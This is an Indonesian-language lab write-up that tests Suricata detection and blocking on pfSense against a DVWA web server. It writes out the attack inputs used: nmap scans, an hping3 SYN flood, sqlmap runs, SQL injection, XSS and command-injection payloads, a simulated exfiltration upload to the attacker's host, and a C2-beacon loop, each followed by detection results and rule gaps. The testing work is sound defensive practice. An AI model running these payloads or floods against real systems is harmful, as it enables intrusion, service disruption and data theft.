# NIDS/NIPS Suricata (pfSense)

## Tujuan

Nguji kemampuan **Suricata di pfSense** (LAN1, interface `em1`) sebagai NIDS (deteksi) sekaligus NIPS (blocking) terhadap serangan network-level: port scanning (Nmap SYN/NULL/Xmas/ping sweep), serangan web (SQLi/XSS/Command Injection), web recon (Nikto/Gobuster/sqlmap), sampai anomali outbound (exfiltration/C2 beacon). Lab ini ngelanjutin verifikasi Inline IPS Mode yang udah confirmed live di [`Infrastructure/suricata-nids-nips/README.md`](../../Infrastructure/suricata-nids-nips/README.md) — fokus di sini ke **skenario serangan terstruktur** (PREP → Fase 1-5 → Report), bukan cuma validasi mode-nya doang.

Writeup ditulis bertahap, nyusul tiap fase playbook kerja dieksekusi — bukan sekaligus di awal.

---

## Prerequisites

- pfSense Suricata sudah terpasang (base IDS) — lihat [`Infrastructure/pfsense-suricata-setup.md`](../../Infrastructure/pfsense-suricata-setup.md)
- Suricata sudah di **Inline IPS Mode** + ruleset custom lengkap (scan detection, web recon) + exposure NAT 0-1023 — lihat [`Infrastructure/suricata-nids-nips/README.md`](../../Infrastructure/suricata-nids-nips/README.md)
- Sentinel WAF proxy live di depan DVWA — lihat [`Infrastructure/waf/sentinel-waf/README.md`](../../Infrastructure/waf/sentinel-waf/README.md)
- Kali Linux terkoneksi ke hotspot yang sama dengan WAN pfSense, di luar firewall

---

## Preparation

Verifikasi topologi, exposure NAT, dan ruleset sebelum skenario serangan (Fase 1-5) dimulai.

**Arsitektur traffic:**

```
[Kali - External Attacker, 192.168.43.x/hotspot]
        │  NAT Port Forward (WAN, 1-1023 → 10.10.10.5)
        ▼
[pfSense WAN] ──Suricata (LAN1/em1, Inline IPS)──► [WAF Sentinel, 10.10.10.5:80]
                                                          │ reverse proxy
                                                          ▼
                                                   [DVWA Web-Server, 10.10.10.10:80]
```

Suricata cuma nempel di interface LAN1 — traffic yang ditolak duluan di WAN (sebelum nyampe NAT/LAN1) gak pernah kelihatan sama Suricata, apapun isi paketnya. Target NAT pfSense adalah **WAF** (`10.10.10.5`), bukan Web-Server langsung — jadi semua traffic attack dari Kali lewat 2 hop (Kali→WAF, WAF→DVWA) yang keduanya sama-sama diawasin Suricata di LAN1.

### Verifikasi

| Cek | Ekspektasi | Hasil |
|---|---|---|
| NAT `1-1023` ke `10.10.10.5` — port 80 | Tetep reachable (jalur normal attack) | ✅ Response `302` redirect ke `login.php` (DVWA via WAF) |
| NAT `1-1023` ke `10.10.10.5` — port lain (misal 22) | Diterusin pfSense (bukan di-block di WAN) | ✅ Terbuka — SSH VM WAF ikut ke-expose (efek samping exposure luas yang disadari, lihat Infrastructure doc) |
| `custom.rules` parse clean di Suricata | `0 rules failed` | ✅ `9484 rules successfully loaded, 0 rules failed` |
| `treshold.config` (rate_filter) ke-load | `threshold-config: Threshold config parsed: N rule(s) found`, N > 0 | ✅ `Threshold config parsed: 7 rule(s) found` — semua 7 `rate_filter` kebaca |
| Kategori ET Open relevan aktif di LAN1 | `emerging-scan.rules`, `emerging-malware.rules`, `emerging-shellcode.rules` dicentang | ✅ Ketiganya dicentang. `emerging-policy.rules` **gak ada** di ruleset ET Open sekarang (kemungkinan udah di-retire) — item ini dicoret dari checklist, bukan gap yang perlu dikejar |

![Verifikasi dari Kali: curl port 80 dapet 302 redirect ke login.php, nc port 22 kebukti open](./asset/01-verifikasi-nat-curl-dvwa-nc-ssh.png)

`curl -I google.com` langsung dari Kali (P-01c, outbound internet) juga confirmed `301 Moved Permanently` ke `www.google.com` — normal:

![curl -I google.com dari Kali: 301 redirect ke www.google.com](./asset/ping-google.png)

Ruleset, exposure NAT, dan kategori ET Open udah fully verified. Satu hal yang perlu diputusin sebelum masuk **Fase 1 (Verifikasi Deteksi Scan, IDS Mode)**: playbook ngasumsiin pfSense di **Legacy Mode** (biar scan cuma ke-alert dulu), tapi device sekarang udah permanen di **Inline Mode** dari lab IPS sebelumnya, dan rule scan (`1000011`-`1000015`) udah `alert` (bukan `drop`) jadi aman buat scan test — tapi rule web-attack/recon lain (`1000003`, `1000004`, `1000017`, `1000101`, `1000104`) udah `drop`, jadi traffic non-scan bakal langsung ke-block walau fase-nya "cuma observasi". **Keputusan:** lanjut apa adanya (drop aktif) pas masuk Fase 3-4 — payload attack/recon yang beneran keblokir dianggap bukti IPS prevention kerja, bukan masalah yang perlu direvert.

Preparation ditutup 2026-12-08 15:18 (WIB): folder kerja `~/lab/{logs,output,screenshots}` + `laporan.md` disiapin di Kali, 2 tab browser Suricata Alerts & Blocks dibuka.

---

## Fase 1 — Verifikasi Deteksi Scan (IDS Mode)

> Tujuan: pastikan Suricata ngelihat & nyatet aktivitas scan. Mode: rule scan (`1000011`-`1000015`) base action `alert`. Target: IP NAT pfSense (`192.168.43.100`) port 80.

### F1-01: Scan Dasar (SYN)

```bash
nmap -sS -p 80 192.168.43.100 -oN lab/logs/f1_syn_scan.txt
```

| Cek | Ekspektasi | Hasil |
|---|---|---|
| Scan selesai | Tanpa error | ✅ `80/tcp open http`, selesai 0.15s |
| Alert muncul | Scan kedetect | ✅ `sid:1000011` "SCAN Nmap SYN scan: banyak SYN dari satu sumber" |

### F1-02: Version Detection

```bash
nmap -sV -p 80 192.168.43.100 -oN lab/logs/f1_version_scan.txt
```

| Cek | Ekspektasi | Hasil |
|---|---|---|
| Scan selesai | Tanpa error | ✅ `80/tcp open http nginx`, selesai 13.6s |
| Alert muncul | Scan + fingerprint kedetect | ✅ `sid:1000011` + `sid:1000015` "SCAN Nmap NSE: user-agent Nmap scripting engine" + ET `sid:2009358` "ET SCAN Nmap Scripting Engine User-Agent Detected" + `sid:1000103` "WEB-RECON Header FingerPrint Strange" |

**Temuan rate_filter escalation:** meski `sid:1000015` base action-nya `alert` di `custom.rules`, `treshold.config` punya `rate_filter` sid ini dengan `count 1, seconds 60, new_action drop` — begitu hit pertama match, match berikutnya dalam window 60 detik ke-escalate otomatis jadi `drop`. Kebukti di log: beberapa match `sid:1000015` berikutnya muncul dengan tag `[Drop]`. Tapi scan `nmap -sV` tetap selesai normal dan dapet hasil `nginx` — drop ini kemungkinan cuma kena request duplikat/tambahan, gak ganggu hasil akhir scan. **Konsekuensi:** klaim "Fase 1 = IDS murni/alert-only" gak 100% akurat buat sid `1000012`,`1000013`,`1000014`,`1000015`,`1000102`,`1000103` — semua punya `rate_filter` dengan `count` rendah (1-20) yang bisa escalate ke `drop` otomatis walau base rule `alert`, beda dari `1000011` (SYN scan, `count 15/5s`, butuh burst lebih besar).

### F1-03: TCP Flag Anomaly (Xmas + NULL)

```bash
nmap -sX -p 80 192.168.43.100 -oN lab/logs/f1_xmas_scan.txt
nmap -sN -p 80 192.168.43.100 -oN lab/logs/f1_null_scan.txt
```

| Cek | Ekspektasi | Hasil |
|---|---|---|
| Scan selesai | Tanpa error | ✅ Keduanya `80/tcp open\|filtered` (no response dari target — state ambigu, standar buat stealth scan tipe ini) |
| Alert muncul | `sid:1000012` (NULL) / `sid:1000013` (Xmas) | ❌ **GAP** — nihil, gak ada alert sama sekali buat kedua sid di log Suricata, padahal rule-nya ada (`flags:0` buat NULL, `flags:FPU` buat Xmas) |

Gap dicatat apa adanya, belum di-debug root cause-nya sesi ini.

### F1-04: Agresif Scan (Opsional)

```bash
nmap -A 192.168.43.100 -oN lab/logs/f1_aggressive_scan.txt
```

| Cek | Ekspektasi | Hasil |
|---|---|---|
| Scan selesai | Tanpa error | ✅ Port 22 (`OpenSSH 10.2p1`) + 80 (`nginx`) kebuka, 146s |
| Alert muncul | Banyak alert sekaligus | ✅ Burst besar — puluhan match `sid:1000011`, `sid:1000015` (+ escalate `[Drop]` berulang), `sid:1000103`, plus noise decoder (`SURICATA Applayer Mismatch`, `STREAM pkt seen on wrong thread`) dari 2 hop Kali→WAF→DVWA |

![Terminal Kali: F1-01 SYN scan, F1-02 version scan, F1-03 Xmas scan, awal F1-03 NULL scan](./asset/f-01-1.png)

![Terminal Kali: lanjutan F1-03 NULL scan, F1-04 aggressive scan](./asset/f-01-2.png)

### Gate Fase 1

**✅ PASSED** — alert `SCAN` jauh di atas minimal 1 yang disyaratkan playbook. Lanjut ke Fase 2 (Uji Pemblokiran Scan / IPS Mode).

---

## Fase 2 — Uji Pemblokiran Scan (IPS Mode)

> Tujuan: pastikan Suricata beneran memblokir scan. Target: IP NAT pfSense (`192.168.43.100`) port 80.

### F2-01: Aktivasi IPS

| Cek | Ekspektasi | Hasil |
|---|---|---|
| `IPS Mode` | Inline Mode | ✅ sudah Inline (reuse config dari lab IPS sebelumnya, gak perlu re-aktivasi) |
| `Run Mode` | Workers | ✅ |
| `Block Offenders` | checked/unchecked gak masalah | Kecentang di screenshot, tapi field ini (+ Legacy blocking terkait) auto-ignored selama Inline Mode aktif — lihat [`Infrastructure/suricata-nids-nips/README.md`](../../Infrastructure/suricata-nids-nips/README.md) |

![Alert and Block Settings: IPS Mode Inline, Run Mode Workers](./asset/Screenshot%202026-12-08%20at%2016.22.17.png)

### F2-02: Ulangi Scan

```bash
nmap -sS -p 80 192.168.43.100 -oN lab/logs/f2_syn_scan_ips.txt
```

| Cek | Ekspektasi (playbook) | Hasil |
|---|---|---|
| Port | `filtered` | ❌ tetep `open`, scan selesai normal 0.17s, gak ada timeout |
| Suricata Blocks | entri IP Kali muncul | — (gak dicek, port emang gak keblokir) |
| Alert status | `Drop` | ❌ `sid:1000011` fire sebagai alert biasa (bukan `[Drop]`) |

**Analisis:** ini **bukan misconfig** — base action rule `1000011` tetep `alert`, dan blocking cuma bisa kejadian lewat escalate `rate_filter` (`count 15, seconds 5`). Scan `-p 80` (1 port doang) cuma ngasilin 1 hit, jauh di bawah threshold 15 dalam 5 detik, jadi gak pernah ke-escalate ke `drop`. Konsisten sama temuan Fase 1: blocking di setup ini **per-signature/per-volume**, bukan otomatis nge-block begitu IPS Mode aktif. Per Gate literal playbook ("STOP jika scan masih berhasil"), hasil ini kelihatan kayak gagal — tapi penyebabnya test volume rendah, bukan config Inline Mode yang salah (F2-01 udah confirmed benar). Lanjut ke F2-03 yang volumenya jauh lebih besar buat beneran nguji blocking.

### F2-03: Uji Tool Lain

```bash
sudo hping3 -S --flood -p 80 -c 100 192.168.43.100
curl -v --connect-timeout 5 http://192.168.43.100
```

| Cek | Ekspektasi | Hasil |
|---|---|---|
| `hping3` flood | Timeout / no response | ✅ `9.525.922 packets transmitted, 0 received, 100% packet loss` — **catatan:** flag `-c 100` ternyata gak ngebatesin jumlah paket di mode `--flood`, hping3 terus ngirim sampai di-`Ctrl+C` manual |
| `curl` (pas flood masih jalan) | `Connection timed out` | ✅ `curl: (28) Connection timed out after 5002 milliseconds` |
| Suricata Alerts | status `Drop` | ✅ window `17:44:00`-`17:45:22`: **52.962 hit** `sid:1000011`, **52.823** di antaranya ke-tag `[Drop]` — escalate ke drop ~1 detik setelah flood mulai |

![Terminal Kali: curl timeout saat hping3 flood jalan, hping statistic 100% packet loss, curl 302 Found setelah flood di-stop, mulai flood lagi](./asset/f2-03-hping-curl-result.png)

**Temuan:** setelah `hping3` di-stop, `curl` ulang langsung dapet `302 Found` normal lagi — pemulihan akses kerasa cepat ("beberapa detik"), padahal `rate_filter` sid `1000011` di `treshold.config` punya `timeout 300` (harusnya efek drop nempel 5 menit sejak match terakhir). Dicatat apa adanya sebagai temuan terbuka, gak didebat root cause-nya — bisa jadi emang udah lewat 300 detik beneran pas tes ulang dilakuin, belum diverifikasi presisi.

### F2-04: Reset Block

Gak ada aksi manual "hapus IP dari Blocks" yang diambil — akses pulih sendiri begitu `hping3` berhenti ngirim traffic matching, konsisten sama mekanisme **per-signature/per-volume drop** (Inline Mode + `rate_filter`), bukan Legacy "Block Offenders" full IP-ban yang butuh dihapus manual dari tab Blocks.

### Gate Fase 2

**✅ PASSED** (lewat F2-03) — alert `Drop` kebukti jalan, `curl` kena `Connection timed out` pas traffic match threshold. F2-02 sendiri (single-port scan) emang gak nembus threshold, tapi itu udah dijelasin di atas sebagai batasan desain rule, bukan kegagalan config IPS. Lanjut ke Fase 3 (Uji Serangan Web/DVWA).

---

## Catatan Tambahan — Triase Alert Outbound (sid 1000008)

Di luar skenario terjadwal Fase 1-2, muncul alert `sid:1000008` ("outbound non-web-port") buat koneksi `10.10.10.10:47312 -> 34.54.253.51:443`. Ditriase manual:

```bash
sudo ss -antp
# ESTAB  0  0  10.10.10.10:47312  34.54.253.51:443  users:(("rphcp",pid=11811,fd=3))

sudo ps -ww -p 11811 -o pid,ppid,user,lstart,args
# PID 11811, PPID 1, root, /bin/rphcp -d AAAA...
```

**Hasil triase:** proses `rphcp` (PID 11811, parent PID 1) adalah agent **LimaCharlie EDR** yang terpasang di Web-Server — koneksi outbound ke `34.54.253.51:443` adalah heartbeat/check-in rutin ke manager server LimaCharlie, terjadi tiap 5 menit. Dikonfirmasi **false positive / known-good egress**, bukan C2 beacon beneran.

**Tuning:** ditambahin rule `pass` baru di `custom.rules`:

```
pass tcp $HTTP_SERVERS any -> 34.54.253.51 443 (msg:"PASS EDR agent Lima Charlie to manager traffic - known good egress"; flow:to_server,established; sid:1000019; rev:1;)
```

Konsisten sama pola allowlist existing (`sid:1000009` Wazuh agent↔manager, `sid:1000018` Ubuntu mirror) — tiap kebutuhan egress baru yang legit ditambah manual satu-satu, sesuai filosofi zero-trust/manual-calibration yang dipilih buat rule `1000005`/`1000008`.

---

## Fase 3 — Uji Serangan Web (DVWA)

> Tujuan: uji DPI Suricata terhadap serangan aplikasi web. Target: DVWA via NAT pfSense (`192.168.43.100`). Device permanen Inline Mode (bukan toggle IDS→IPS kayak asumsi playbook) — semua rule `drop` langsung aktif dari awal fase ini, sesuai keputusan "lanjut apa adanya" di Preparation.

### F3-01: SQL Injection

```bash
# manual, form SQL Injection:
' OR '1'='1

# sqlmap
sqlmap -u "http://192.168.43.100/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=...; security=low" --batch --dbs --output-dir=lab/output/sqlmap
```

| Cek | Hasil |
|---|---|
| Payload `' OR '1'='1` manual | ❌ **GAK ke-drop** — response DVWA tetep nampilin 5 user (admin, Gordon, Hack, Pablo, Bob), gak ada alert sama sekali (bukan cuma rule kita, ET Open generic juga gak ada yang nyangkut) |
| `sqlmap --dbs` | ✅ **ke-drop** — `sid:1000104` "WEB-RECON SqlMap User-Agent" (custom, Drop) + `sid:2008538` "ET SCAN Sqlmap SQL Injection Scan" (ET Open, alert) sama-sama fire |
| Payload lanjutan `' Group BY 1-- -` manual | ✅ **ke-drop** — `sid:1000017` "SQLi Attempt Detected" (custom) fire, sesuai desain rule (butuh keyword `group by`/`--`, bukan boolean `OR` doang) |

![DVWA SQL Injection: payload ' OR '1'='1 berhasil nampilin 5 user, gak ke-drop](./asset/f3-01-sqli-unblocked-response.png)

![Suricata Alerts: sqlmap ke-drop sid 1000104 + alert ET 2008538](./asset/f3-01-sqlmap-alerts.png)

![Suricata Alerts: payload ' Group BY 1-- - ke-drop sid 1000017](./asset/f3-01-sqli-groupby-drop.png)

**Temuan (gap dikonfirmasi empiris):** payload boolean-based klasik (`' OR '1'='1`) adalah **blind spot nyata** — bukan cuma rule custom kita yang gak nyangkut (`1000017` emang didesain butuh keyword SQL spesifik), tapi **ET Open generic juga gak ada yang fire**. PR buat lanjutan: tambahin rule custom yang nyangkut pola boolean-based (`' OR`, `' AND`, dst) kalau mau nutup gap ini.

### F3-02: XSS — Reflected vs Stored

Di luar F3-02 playbook (cuma Reflected), dites juga perbandingan ke **XSS Stored** (form guestbook) buat ngebuktiin scope rule `1000004`.

```bash
# XSS Reflected (GET):
<script>alert(1)</script>

# XSS Stored/guestbook (POST txtName/mtxMessage) — sama payload
```

| Cek | Hasil |
|---|---|
| XSS Reflected | ❌ **GAK ke-drop rule kita** (`1000004` scope POST doang, payload ini lewat GET) — tapi **ET Open generic fire**: `sid:2009714` "ET WEB_SERVER Script tag in URI Possible Cross Site Scripting Attempt" (alert) |
| XSS Stored (guestbook) | ✅ **ke-drop** — `sid:1000004` "Detect Stored XSS payload in POST Body (DVWA guestbook txtName/mtxMessage)" fire, sesuai scope asli rule (POST) |

![Suricata Alerts: XSS Stored ke-drop sid 1000004](./asset/f3-02-xss-stored-drop.png)

![Suricata Alerts: XSS Reflected ke-alert ET generic sid 2009714](./asset/f3-02-xss-reflected-alert.png)

**Kesimpulan:** reflected XSS **udah ke-secure dari ET Open default rule** (alert, bukan drop — konsisten base action ET Open di ruleset ini), tapi **rule custom kita belum nutup** karena `1000004` scope-nya sengaja cuma POST (origin dari lab command-injection/guestbook). **PR dicatat:** tambahin varian GET buat nutup reflected XSS kalau mau custom rule sendiri yang nge-drop-nya (bukan cuma ngandelin ET Open).

### F3-03: Command Injection

```bash
127.0.0.1; whoami
127.0.0.1| id
```

| Cek | Hasil |
|---|---|
| Separator `;id` | ✅ ke-drop — `sid:1000003` "Detect Command Injection separators in POST Body" |
| Separator `\|id` | ✅ ke-drop — sama `sid:1000003` (pcre-nya emang udah nyakup kedua separator) |

![Suricata Alerts: command injection ke-drop sid 1000003](./asset/f3-03-command-injection-drop.png)

### F3-04: Uji IPS untuk Serangan Web

Gak jadi langkah terpisah — karena device udah permanen Inline Mode dari awal fase ini, blocking buat SQLi (`1000017`), XSS Stored (`1000004`), Command Injection (`1000003`), dan sqlmap (`1000104`) udah kebukti kejadian langsung pas F3-01-03 di atas.

### Gate Fase 3

**✅ PASSED** — alert web (SQLi, XSS, Command Injection, sqlmap) kebukti muncul, jauh di atas minimal 1 yang disyaratkan. Dua gap dicatat buat PR lanjutan: SQLi boolean-based (`' OR`) dan XSS Reflected (GET) belum ada custom rule yang nutup. Lanjut ke Fase 4 (Web Reconnaissance & Deteksi Scanner).

---

## Fase 4 — Web Reconnaissance & Deteksi Scanner

> Tujuan: uji deteksi Suricata terhadap tools recon otomatis. Target: DVWA via NAT pfSense. F4-00a ("kembali ke IDS") di-skip sama kayak Fase 3 — device tetep Inline Mode dari awal.

### F4-01: Nikto Web Scanner

```bash
nikto -h http://192.168.43.100 -output lab/logs/f4_nikto.txt
```

| Cek | Hasil |
|---|---|
| Scan selesai | ✅ Selesai penuh — ketemu `.git/HEAD`+`.git/config` exposure, directory indexing (`/docs/`,`/config/`,`/tests/`,`/database/`), `login.php`, beberapa security header kurang |
| Alert dominan | `sid:1000103` "WEB-RECON Header FingerPrint Strange" (alert) berulang-ulang, dibarengi noise `sid:1000102` (high-rate 404) + `sid:1000011` (SYN scan) |

![Suricata Alerts selama Nikto scan: 1000102 + 1000011](./asset/f4-01%20ss%20nikto.png)

**Temuan (belum di-debug, dicatat terbuka):** scan Nikto tool asli **gak keblokir** rule `sid:1000101` ("Nikto/SQLMap User-Agent", scope `content:"Nikto"` di UA) — padahal Nikto v2.6.1 defaultnya ngirim UA yang ngandung string "Nikto". Beda sama tes manual F4-04 di bawah (`curl -A "nikto"`) yang justru ke-drop rule yang sama. Kemungkinan UA string asli Nikto beda format dari yang diasumsikan, belum dikonfirmasi root cause-nya.

### F4-02: Gobuster Directory Enumeration

```bash
gobuster dir -u http://192.168.43.100 -w /usr/share/wordlists/dirb/common.txt -o lab/logs/f4_gobuster.txt
```

| Cek | Hasil |
|---|---|
| Scan selesai | ❌ **Di-cancel manual** di sekitar entry ke-2000 wordlist — makin lambat & mulai kena RTO (retransmission timeout), ditafsirkan sebagai efek blocking jalan |
| Alert dominan | `sid:1000103` "WEB-RECON Header FingerPrint Strange" (alert) berulang-ulang + `sid:1000011` (SYN scan noise) |

![Suricata Alerts selama Gobuster scan: 1000103 berulang + 1000011](./asset/f4-02%20ss%20gobuster.png)

`f4_gobuster.txt` kosong (0 byte) karena scan di-cancel sebelum sempat nulis output — gak ada direktori yang berhasil di-enumerate dan disimpan.

### F4-03: SQLMap Scanner Mode

```bash
sqlmap -u "http://192.168.43.100/dvwa/vulnerabilities/sqli/?id=1" --cookie="PHPSESSID=...; security=low" --batch --level=1 --risk=1
```

| Cek | Hasil |
|---|---|
| Alert | ✅ `sid:1000104` "WEB-RECON SqlMap User-Agent" (custom, drop) + `sid:2008538` "ET SCAN Sqlmap SQL Injection Scan" (ET Open, alert) — konsisten sama hasil F3-01 |

![Suricata Alerts: sqlmap scanner mode, 1000104 drop + 2008538 alert](./asset/f4-03%20ss%20sqlmap.png)

### F4-04: Custom User-Agent

```bash
curl -A "sqlmap/1.0" http://192.168.43.100/dvwa/
curl -A "nikto" http://192.168.43.100/dvwa/
curl -A "masscan" http://192.168.43.100/dvwa/
```

| UA | Hasil |
|---|---|
| `sqlmap/1.0` | ✅ ke-drop — `sid:1000104` + ET `2008538` |
| `nikto` | ✅ ke-drop — `sid:1000101` "WEB-RECON Nikto/SQLMap User-Agent" |
| `masscan` | ❌ **lolos, gak ke-drop** — sesuai prediksi, gak ada rule custom yang match UA `masscan` spesifik (`1000103` cuma ngecek header `Accept` ilang, bukan UA string) |

![Suricata Alerts: curl UA sqlmap ke-drop sid 1000104](./asset/f4-04%20sqlmap%20curl%20ua.png)

![Suricata Alerts: curl UA nikto ke-drop sid 1000101](./asset/f4-04%20nikto%20curl%20ua.png)

**PR dicatat:** gap UA `masscan` (dan scanner lain yang gak nge-spoof UA Nikto/sqlmap) belum ada custom rule yang nutup — kandidat rule baru kalau mau nutup.

### Gate Fase 4

**✅ PASSED** — alert scanner (`1000101`,`1000102`,`1000103`,`1000104`, ET `2008538`) kebukti muncul jauh di atas minimal 1. Lanjut ke Fase 5 (Koneksi Outbound & Deteksi Anomali).

---

## Fase 5 — Koneksi Outbound & Deteksi Anomali

> Tujuan: uji deteksi Suricata terhadap traffic keluar mencurigakan (exfiltration, C2 beacon). **Beda dari Fase 1-4**: traffic source di fase ini dari **Web-Server (`10.10.10.10`) via SSH**, bukan Kali — karena Kali duduk di luar pfSense (hotspot), traffic-nya gak pernah lewat LAN1. Fase ini nyimulasiin skenario "host LAN1 yang kecompromise lagi exfil/beacon keluar", bukan attacker eksternal.

### F5-00: Persiapan

SSH ke Web-Server, verifikasi konektivitas outbound dasar masih normal:

```bash
curl -I https://google.com
```

![SSH ke Web-Server, verifikasi curl -I google.com](./asset/f5-00%20ping%20google%20form%20ssh.png)

### F5-01: Large Outbound Transfer

```bash
mkdir -p ~/lab/output
dd if=/dev/urandom of=~/lab/output/large_file.bin bs=1M count=20
curl --upload-file /home/anang/lab/output/large_file.bin http://<IP-Kali>:8080/
```

| Cek | Hasil |
|---|---|
| Upload ke `0x0.st` (multipart POST) | ❌ **Gak relevan** — servis nolak upload secara sepihak ("uploads disabled... AI botnet spam"), bukan diblokir Suricata |
| Upload ke `transfer.sh` (PUT) | ❌ **Gak relevan** — `curl: (28) Failed to connect... Connection timed out` ke IP asli (`144.76.136.153`), server publiknya sendiri unreachable, dikonfirmasi juga gagal connect ke homepage polos (bukan masalah firewall kita) |
| Upload ke receiver custom (Python `http.server` manual di Kali, port 8080, PUT) | ✅ **Berhasil** — 20MB diterima penuh |
| Alert | ✅ `sid:1000008` "LOCAL Outbound TCP connection from web server to external host on non-web port" fire ke `192.168.43.111:8080` (IP Kali) |

![Suricata Alerts: upload besar ke receiver Kali, sid 1000008 fire ke 192.168.43.111:8080](./asset/f5-01-suricata-1000008-upload-kali.png)

**Catatan penting:** `sid:1000005` (drop GET $HTTP_SERVERS→$EXTERNAL_NET) **dari awal gak relevan** buat test ini — baik `curl -F` (POST) maupun `curl --upload-file` (PUT) bukan method `GET`, jadi gak pernah match rule itu apapun protokolnya (HTTP/HTTPS). Yang kebukti jalan justru `sid:1000008`, dan itu cuma `alert` (bukan `drop`, threshold `count 2/300s`) — jadi transfer besar tetap **lolos**, cuma ke-log aja. Konsisten sama temuan di "Catatan Tambahan" sebelumnya: `$HTTP_PORTS` default gak nyakup 443, jadi semua request ke port custom (8080) atau HTTPS (443) ke luar ke-anggep "non-web port" sama rule ini.

### F5-02: DNS Query Anomaly

```bash
for i in $(seq 1 50); do
  dig $(head -c 50 /dev/urandom | base64 | tr -d '=+/' | head -c 40).example.com
done
```

| Cek | Hasil |
|---|---|
| Query selesai | ✅ 50x query subdomain random ke `example.com`, semua `NOERROR` via resolver lokal (`127.0.0.53`), delegasi ke `elliott.ns.cloudflare.com` |
| Alert muncul | ❌ **GAP** — nihil, gak ada rule (custom maupun ET Open) yang fire buat pola DNS subdomain random/DGA-like ini |

![Terminal SSH Web-Server: 50x dig query subdomain random ke example.com, selesai normal](./asset/f5-02-dns-query-anomaly-ssh.png)

**Gap dicatat apa adanya:** gak ada rule DNS-specific aktif di ruleset sekarang (custom atau `emerging-dns.rules`) yang nyangkut pola query subdomain acak high-volume — baik dari sisi volume (50 query beruntun) maupun pola string (karakter random, konsisten DGA). PR buat lanjutan kalau mau nutup gap ini.

### F5-03: Koneksi ke Domain Test Malware (EICAR)

```bash
curl -I http://malware.wicar.org/data/eicar.com
curl -I http://malware.wicar.org/data/eicar.txt
curl -o ~/lab/output/eicar.com http://malware.wicar.org/data/eicar.com
```

| Cek | Hasil |
|---|---|
| `curl -I eicar.com` (HEAD) | ✅ `200 OK`, **gak ada alert** |
| `curl -I eicar.txt` (HEAD, file gak ada) | ✅ `404 Not Found`, ✅ `sid:1000102` "WEB-RECON Possible scanner - high rate 404 response" fire (alert) |
| `curl -o ... eicar.com` (GET, download beneran) | ❌ Macet total — `Time Spent 03:01`, 0 byte diterima | ✅ `sid:1000005` "LOCAL Outbound HTTP request from web server to external host - possible C2 payload staging" fire sebagai **`[Drop]`** (row merah/highlighted) |

![Terminal SSH Web-Server: 3 command EICAR — HEAD 200, HEAD 404, GET macet](./asset/f5-03-eicar-curl-ssh.png)

![Suricata Alerts: sid 1000005 DROP (merah) untuk GET eicar.com + sid 1000102 alert untuk HEAD eicar.txt 404](./asset/f5-03-suricata-1000005-drop-1000102-alert.png)

**Temuan kunci:** ini pembuktian langsung kenapa `sid:1000005` cuma match `http.method GET` — dua request `curl -I` (method `HEAD`) **lolos tanpa terdeteksi sama sekali** oleh rule ini, sementara request `curl -o` (method `GET` beneran) langsung **ke-drop**, konsisten sama desain rule. EICAR sendiri gak ketrigger rule malware-specific apapun (sesuai catatan playbook — EICAR itu test-string AV, bukan payload network, jadi wajar gak ada signature khusus).

### F5-04: Simulasi C2 Beacon (Opsional)

```bash
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{http_code}\n" https://httpbin.org/get
  sleep 3
done
```

| Cek | Hasil |
|---|---|
| 20x request terkirim | ✅ Semua `200`, interval ~3 detik konsisten (pola beacon) |
| Alert muncul | ✅ Cuma **2 entri** `sid:1000008` yang ke-log (dst `44.209.237.184:443`), padahal 20x koneksi dikirim |

![Terminal SSH Web-Server: 20x curl loop ke httpbin.org, semua 200](./asset/f5-04-c2-beacon-curl-loop.png)

![Suricata Alerts: cuma 2 entri sid 1000008 yang ke-log dari 20x request beacon](./asset/f5-04-suricata-1000008-only-2-alerts.png)

**Gap dicatat (threshold nutupin volume beaconing):** `sid:1000008` punya `threshold:type limit, track by_src, count 2, seconds 300` — artinya Suricata **cuma nge-log maksimal 2 alert per 300 detik per source IP**, walau kondisi rule-nya match di lebih banyak paket (kemungkinan besar semua 20 request match, karena port 443 gak masuk `$HTTP_PORTS`, konsisten temuan sebelumnya). Konsekuensinya: rule ini **gak cocok buat deteksi beaconing beneran** — ciri khas C2 beacon itu justru koneksi berulang konsisten, tapi `type limit` di sini malah mendiamkan sinyal volumenya sendiri setelah 2 hit pertama. PR dicatat: kalau mau deteksi beaconing, butuh pendekatan beda (misal `threshold:type both` buat ngitung tetap nge-log per interval, atau rule terpisah khusus pattern-interval).

### F5-05: Uji IPS Outbound

```bash
curl -o ~/lab/output/eicar2.com http://malware.wicar.org/data/eicar.com
```

| Cek | Hasil |
|---|---|
| Ulangi download EICAR (GET) dari Web-Server | ✅ Ke-drop lagi — `sid:1000005`, konsisten sama F5-03 |
| Cek tab **Blocks** | ❌ **Kosong** — gak ada entri IP sama sekali, baik Web-Server maupun Kali |

**Temuan (konsisten sama Fase 2):** tab **Blocks** di pfSense cuma kepake buat mekanisme **Legacy Mode** (`Block Offenders` IP-ban), dan field itu udah dikonfirmasi auto-ignored selama **Inline Mode** aktif (lihat [`Infrastructure/suricata-nids-nips/README.md`](../../Infrastructure/suricata-nids-nips/README.md)). Jadi walau `sid:1000005` beneran nge-drop traffic (kebukti di log Alerts sebagai `[Drop]`), gak ada jejak di tab Blocks karena blocking-nya **per-paket/per-signature** (Inline Mode), bukan full IP-ban. Konsisten penuh sama pola yang sama ditemukan di F2-04 — bukti blocking yang valid ada di **Alerts log**, bukan di tab Blocks, selama device di Inline Mode.

### Gate Fase 5

**✅ PASSED** — alert outbound anomaly kebukti muncul lebih dari minimal 1 yang disyaratkan: `sid:1000005` (drop GET plain-HTTP), `sid:1000008` (non-web-port, alert-only karena threshold limit), `sid:1000102` (high-rate 404). Tiga gap dicatat buat PR lanjutan: DNS DGA-like query (F5-02) gak ada rule yang nyangkut, rule beaconing (`1000008`) ketutup volume-nya sama threshold `type limit`, dan tab Blocks gak relevan dipakai sebagai bukti blocking selama Inline Mode. Lab PREP s.d. Fase 5 selesai — lanjut ke REPORT (dokumentasi akhir).

---

## REPORT — Ringkasan & Analisis

### Executive Summary

